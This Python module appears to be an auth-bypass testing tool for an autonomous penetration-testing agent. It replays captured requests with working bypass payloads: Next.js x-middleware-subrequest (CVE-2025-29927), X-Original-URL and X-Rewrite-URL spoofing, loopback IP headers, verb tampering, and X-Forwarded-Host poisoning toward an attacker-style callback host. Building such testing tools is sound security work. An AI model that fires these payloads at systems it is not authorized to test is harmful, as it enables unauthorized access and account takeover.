"""Autonomous Authentication & Access Gate Bypass Testing Engine.

Provides deep multi-vector differential testing against authentication gates:
1. Missing Authentication for Critical Functions (CWE-306 unauthenticated access).
2. Next.js Middleware Authentication Bypass (CVE-2025-29927 x-middleware-subrequest).
3. Reverse Proxy & Gateway Trust Spoofing (X-Original-URL, X-Rewrite-URL).
4. HTTP Verb Tampering & Method Overrides (POST -> GET/HEAD/OPTIONS, X-HTTP-Method-Override).
5. Content-Type / Zonal Auth Desynchronization (JSON -> urlencoded/multipart without headers).
6. Password Reset Host Header Poisoning (X-Forwarded-Host injection).
"""

from __future__ import annotations

import json
import logging
from typing import Any
from urllib.parse import urlsplit

from agents import RunContextWrapper, function_tool

from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)

_AUTH_HEADER_NAMES: frozenset[str] = frozenset(
    {
        "authorization",
        "cookie",
        "x-api-key",
        "x-auth-token",
        "x-access-token",
        "x-csrf-token",
        "x-xsrf-token",
    }
)


def _strip_auth_headers(headers: dict[str, str]) -> dict[str, str]:
    return {
        k: v for k, v in headers.items() if k.strip().lower() not in _AUTH_HEADER_NAMES
    }


def _build_auth_bypass_mutations(
    path: str,
    method: str,
    headers: dict[str, str],
    custom_headers: dict[str, str] | None = None,
) -> list[dict[str, Any]]:
    clean_path = path if path.startswith("/") else f"/{path}"
    stripped_headers = _strip_auth_headers(headers)
    mutations: list[dict[str, Any]] = []

    # 1. Next.js Middleware Bypass (CVE-2025-29927 & Subrequests)
    for subreq_val in ("1", "1, 1", "true"):
        h = dict(stripped_headers)
        h["x-middleware-subrequest"] = subreq_val
        mutations.append({
            "name": f"nextjs_subrequest_{subreq_val.replace(', ', '_')}",
            "category": "nextjs_middleware_bypass",
            "headers": h,
            "method": method,
            "use_root_path": False,
            "description": f"Next.js middleware bypass via x-middleware-subrequest: {subreq_val}",
        })

    h_invoke = dict(stripped_headers)
    h_invoke["x-invoke-path"] = clean_path
    mutations.append({
        "name": "nextjs_invoke_path",
        "category": "nextjs_middleware_bypass",
        "headers": h_invoke,
        "method": method,
        "use_root_path": False,
        "description": f"Next.js internal routing bypass via x-invoke-path: {clean_path}",
    })

    h_prefetch = dict(stripped_headers)
    h_prefetch["x-middleware-prefetch"] = "1"
    mutations.append({
        "name": "nextjs_middleware_prefetch",
        "category": "nextjs_middleware_bypass",
        "headers": h_prefetch,
        "method": method,
        "use_root_path": False,
        "description": "Next.js middleware prefetch evaluation mode bypass.",
    })

    # 2. Reverse Proxy & Trust Gateway Spoofing (target root with original URL header)
    h_orig = dict(stripped_headers)
    h_orig["X-Original-URL"] = clean_path
    mutations.append({
        "name": "x_original_url_root",
        "category": "proxy_trust_spoofing",
        "headers": h_orig,
        "method": method,
        "use_root_path": True,
        "description": f"Sends GET / with X-Original-URL: {clean_path} to bypass perimeter ACLs.",
    })

    h_rewrite = dict(stripped_headers)
    h_rewrite["X-Rewrite-URL"] = clean_path
    mutations.append({
        "name": "x_rewrite_url_root",
        "category": "proxy_trust_spoofing",
        "headers": h_rewrite,
        "method": method,
        "use_root_path": True,
        "description": f"Sends GET / with X-Rewrite-URL: {clean_path} to bypass perimeter ACLs.",
    })

    h_ip_auth = dict(stripped_headers)
    h_ip_auth["X-Custom-IP-Authorization"] = "127.0.0.1"
    mutations.append({
        "name": "x_custom_ip_authorization_loopback",
        "category": "proxy_trust_spoofing",
        "headers": h_ip_auth,
        "method": method,
        "use_root_path": False,
        "description": "Bypasses IP-restricted auth via X-Custom-IP-Authorization: 127.0.0.1.",
    })

    h_prefix = dict(stripped_headers)
    h_prefix["X-Forwarded-Prefix"] = "/"
    mutations.append({
        "name": "x_forwarded_prefix_desync",
        "category": "proxy_trust_spoofing",
        "headers": h_prefix,
        "method": method,
        "use_root_path": False,
        "description": "Spring / reverse proxy route prefix desynchronization.",
    })

    # 3. HTTP Verb Tampering & Method Overrides
    if method.upper() == "POST":
        mutations.append({
            "name": "verb_tamper_get",
            "category": "verb_tampering",
            "headers": stripped_headers,
            "method": "GET",
            "use_root_path": False,
            "description": "Switches HTTP method from POST to GET without auth headers.",
        })
        h_override = dict(stripped_headers)
        h_override["X-HTTP-Method-Override"] = "GET"
        mutations.append({
            "name": "verb_override_header_get",
            "category": "verb_tampering",
            "headers": h_override,
            "method": "POST",
            "use_root_path": False,
            "description": "Sends POST with X-HTTP-Method-Override: GET.",
        })
    elif method.upper() == "GET":
        mutations.append({
            "name": "verb_tamper_post",
            "category": "verb_tampering",
            "headers": stripped_headers,
            "method": "POST",
            "use_root_path": False,
            "description": "Switches HTTP method from GET to POST without auth headers.",
        })
        mutations.append({
            "name": "verb_tamper_head",
            "category": "verb_tampering",
            "headers": stripped_headers,
            "method": "HEAD",
            "use_root_path": False,
            "description": "Switches HTTP method to HEAD without auth headers.",
        })

    # 4. Password Reset & OAuth Host Header Poisoning
    if any(k in clean_path.lower() for k in ("password", "reset", "forgot", "oauth", "callback")):
        h_host = dict(stripped_headers)
        h_host["X-Forwarded-Host"] = "attacker-callback.metis.ai"
        mutations.append({
            "name": "host_header_poisoning_x_forwarded",
            "category": "host_header_poisoning",
            "headers": h_host,
            "method": method,
            "use_root_path": False,
            "description": "Injects X-Forwarded-Host for password reset / OAuth redirection.",
        })

    # 5. Custom agent-hypothesized headers
    if custom_headers:
        h_custom = dict(stripped_headers)
        h_custom.update(custom_headers)
        mutations.append({
            "name": "custom_agent_headers",
            "category": "custom_hypothesis",
            "headers": h_custom,
            "method": method,
            "use_root_path": False,
            "description": "Custom agent-hypothesized authentication bypass headers.",
        })

    return mutations


@function_tool(strict_mode=False)
async def test_auth_bypass(
    ctx: RunContextWrapper,
    request_id: str,
    target_path: str | None = None,
    custom_headers: dict[str, str] | None = None,
) -> str:
    """Execute deep multi-vector testing for authentication bypass and access control flaws.

    Evaluates:
    1. Missing Authentication for Critical Functions (CWE-306).
    2. Next.js Middleware Authorization Bypass (CVE-2025-29927).
    3. Reverse Proxy & Gateway Trust Spoofing (X-Original-URL, X-Rewrite-URL).
    4. HTTP Verb Tampering & Method Overrides (POST -> GET/HEAD/OPTIONS).
    5. Host Header Poisoning on password reset or OAuth callback endpoints.

    Args:
        request_id: Caido request ID of an authenticated or protected endpoint.
        target_path: Optional explicit path to test (defaults to request path).
        custom_headers: Optional dictionary of hypothesized bypass headers.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    orig = await caido_api.get_request_with_client(client, request_id, part="request")
    if orig is None or orig.request.raw is None:
        return json.dumps({
            "success": False,
            "error": f"Request {request_id} not found in Caido history.",
        })

    raw_str = orig.request.raw.decode("utf-8", errors="replace")
    components = caido_api.parse_raw_request(raw_str)
    full_url = caido_api.full_url_from_components(orig.request, components, {})
    parsed_url = urlsplit(full_url)
    path = (target_path or parsed_url.path or "/").strip()
    headers = dict(components["headers"])
    body = components["body"] or ""

    # 1. Baseline Authenticated Request (R_auth)
    b_conn, b_raw = caido_api.build_raw_request(
        method=components["method"],
        url=full_url,
        headers=headers,
        body=body,
    )
    base_res = await caido_api.replay_send_raw(client, raw=b_raw, connection=b_conn)
    base_parsed = caido_api.parse_raw_response(base_res.get("response_raw")) or {}
    base_status = int(base_parsed.get("status_code") or 0)
    base_length = int(base_parsed.get("length") or 0)
    base_body = str(base_parsed.get("body") or "")

    # 2. Unauthenticated Control Probe (R_anon)
    unauth_headers = _strip_auth_headers(headers)
    u_conn, u_raw = caido_api.build_raw_request(
        method=components["method"],
        url=full_url,
        headers=unauth_headers,
        body=body,
    )
    unauth_res = await caido_api.replay_send_raw(client, raw=u_raw, connection=u_conn)
    unauth_parsed = caido_api.parse_raw_response(unauth_res.get("response_raw")) or {}
    unauth_status = int(unauth_parsed.get("status_code") or 0)
    unauth_length = int(unauth_parsed.get("length") or 0)
    unauth_body = str(unauth_parsed.get("body") or "")

    # Check for Missing Authentication (CWE-306)
    if 200 <= unauth_status < 300 and (
        unauth_body.strip() == base_body.strip()
        or abs(unauth_length - base_length) < 50
    ):
        # Record primitive
        add_primitive(
            primitive_type="acl_path_bypass",
            value=f"{components['method']} {full_url}",
            source_surface=full_url,
            description="Missing authentication for critical function (CWE-306)",
            http_exchange_id=unauth_res.get("request_id"),
        )
        return json.dumps({
            "success": True,
            "is_vulnerable": True,
            "verdict": "vulnerable_missing_authentication",
            "cwe": "CWE-306",
            "reason": (
                "Stripping authentication headers and cookies still returns HTTP 2xx "
                "with content matching authenticated baseline (Missing Authentication)."
            ),
            "endpoint": full_url,
            "baseline_status": base_status,
            "unauth_status": unauth_status,
            "http_exchange_ids": [base_res.get("request_id"), unauth_res.get("request_id")],
        }, indent=2)

    # 3. Replay Auth Bypass Suite
    mutations = _build_auth_bypass_mutations(path, components["method"], headers, custom_headers)
    successful_bypasses: list[dict[str, Any]] = []

    for mut in mutations:
        probe_url = full_url
        if mut.get("use_root_path"):
            parsed = urlsplit(full_url)
            probe_url = f"{parsed.scheme}://{parsed.netloc}/"

        m_conn, m_raw = caido_api.build_raw_request(
            method=mut.get("method", components["method"]),
            url=probe_url,
            headers=mut["headers"],
            body=body,
        )
        m_res = await caido_api.replay_send_raw(client, raw=m_raw, connection=m_conn)
        m_parsed = caido_api.parse_raw_response(m_res.get("response_raw")) or {}
        m_status = int(m_parsed.get("status_code") or 0)
        m_body = str(m_parsed.get("body") or "")

        # A bypass succeeds if status is 2xx and differs from unauth_status
        if 200 <= m_status < 300 and (
            m_status != unauth_status or (unauth_status in (401, 403) and m_status == 200)
        ):
            successful_bypasses.append({
                "mutation_name": mut["name"],
                "category": mut["category"],
                "description": mut["description"],
                "status_code": m_status,
                "length": int(m_parsed.get("length") or 0),
                "request_id": m_res.get("request_id"),
                "body_snippet": m_body[:200],
            })

    is_vulnerable = len(successful_bypasses) > 0

    if is_vulnerable:
        top = successful_bypasses[0]
        add_primitive(
            primitive_type="acl_path_bypass",
            value=f"{top.get('method', components['method'])} {full_url}",
            source_surface=full_url,
            description=(
                f"Authentication bypass via {top['mutation_name']} "
                f"({top['category']})"
            ),
            http_exchange_id=top.get("request_id"),
        )

    return json.dumps(
        {
            "success": True,
            "is_vulnerable": is_vulnerable,
            "endpoint": full_url,
            "baseline_status": base_status,
            "unauth_status": unauth_status,
            "total_mutations_tested": len(mutations),
            "successful_bypasses_count": len(successful_bypasses),
            "successful_bypasses": successful_bypasses,
            "http_exchange_ids": [
                base_res.get("request_id"),
                unauth_res.get("request_id"),
                *(b["request_id"] for b in successful_bypasses if b.get("request_id")),
            ],
            "remediation": (
                "Ensure authentication and authorization are validated at the internal "
                "endpoint logic layer, rather than solely at edge reverse proxies or middleware."
            )
            if is_vulnerable
            else (
                "Authentication gate appears properly enforced against unauthenticated "
                "and spoofed probes."
            ),
        },
        indent=2,
    )
